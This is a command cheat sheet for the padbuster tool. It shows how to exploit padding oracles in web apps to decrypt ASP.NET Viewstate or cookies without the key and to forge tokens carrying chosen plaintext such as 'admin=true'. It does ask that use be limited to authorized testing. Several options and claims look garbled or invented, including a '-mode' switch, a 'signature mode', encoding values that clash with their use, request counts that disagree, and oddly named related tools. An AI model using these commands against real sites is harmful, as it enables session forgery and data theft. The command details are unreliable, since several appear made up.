# Introduction
+ padbuster is the reference tool for the **bit-flipping/padding oracle attack**: abuse a "your ciphertext is invalid padding" oracle to decrypt (or encrypt) CBC-mode ciphertexts without the key.
+ The textbook victim is ASP.NET Viewstate (MS10-070-era) but it applies anywhere a web app leaks padding validity — encrypted cookies, tokens, hidden fields.
+ It's also a general-purpose CBC manipulator: brute-force block signatures, change encrypted phones, mangle signed viewstate with `--prefix`/`--plaintext`.
+ Highly specialized niche tool — you use it only when your probing of the endpoint shows a distinct "padding error vs MAC error" response difference.

# Commands
1. **The canonical ASP.NET Viewstate decrypt attack:**
```bash
$ padbuster http://target/default.aspx 9W8T7...COOKIESTRING... 8 \
    -encoding 2 -cookies "NS_USER=9W8T7..."
```
+ Signature: `padbuster <url> <encrypted cookie/sample> <block-size>`; the app's error differential leaks the padding to reconstruct plaintext.

2. **INTERACTIVE sample mode when you have multiple plaintext/cipher pairs to work off:**
```bash
$ padbuster http://target/ 214h5...= 8 -encoding 2
```
+ The tool verifies the sample's ciphertext if the server gives you a distinct response — `--no-translate`, `--interactive` guide it through.

3. **Encrypt/rewrite the cookie using an oracle to forge a chosen value (attacker controls viewstate):**
```bash
$ padbuster http://target/default.aspx CANDIDATE_SAMPLE 8 -encoding 2 \
    -plaintext "admin=true" -mode 1
```
+ `-mode 1` switches from decrypt to encrypt-into-a-token; dangerous and typical for viewstate exploitation.

4. **Handle Base64 (encoding 0), HEX (1) or URL-encoded (2) payload input types — match the target:**
```bash
$ padbuster http://target/app BASE64 Sample 16 -encoding 0 -error "Invalid padding"
```
+ Add `-error` yourself if the automatic error detection doesn't lock on; block-size 16 for AES, 8 for DES/3DES.

5. **Brute-force "signature mode" against a binary-search token (deterministic distinct error oracle):**
```bash
$ padbuster http://target/api CIPHER_SAMPLE 16 -encoding 0 --check --error "Padding Error"
```

## Options
+ `-encoding N` — ciphertext format: 0=Base64, 1=hex (lowercase), 2=URL-encoded hex.
+ `-blocksize N` — cipher block bytes (8=3DES/DES, 16=AES) — the numeric argument already covers it.
+ `-error STRING` — the exact error message the server prints on bad padding; this is the oracle you're exploiting.
+ `-mode 0|1` — 0 decrypt (default), 1 encrypt (forge ciphertext for your plaintext).
+ `-plaintext TEXT` — data to embed in your forged token when -mode 1.
+ `--prefix BYTES` — prepend data when encrypting (viewstate chained-signature tricks).
+ `-cookies "name=value"` — let padbuster handle the cookie set for you in one request loop.
+ Number of requests is large (16*N for a block as plaintext bytes); set `-d n/--proxy` and auditing notes.

## Notes
+ Install on Kali: `apt install padbuster` (Perl script, plus dependencies from libwww-perl).
+ Arch: no package; grab https://github.com/GDSSecurity/PadBuster and run `perl padBuster.pl` directly (the real binary name there).
+ It only works if the target *distinguishes* padding errors from MAC/auth failures — with a fresh framework, the bug already got fixed.
+ Request volume: ~128 requests per block per byte — keep it scoped to authorized testing and don't hammer prod.
+ Related tools in the same repo family: `decoder-1.0.sh` (the payload encoder), `EncryptionOracle` demos, and the famous Breach-forked exploit scripts for CVE-2010-3332.
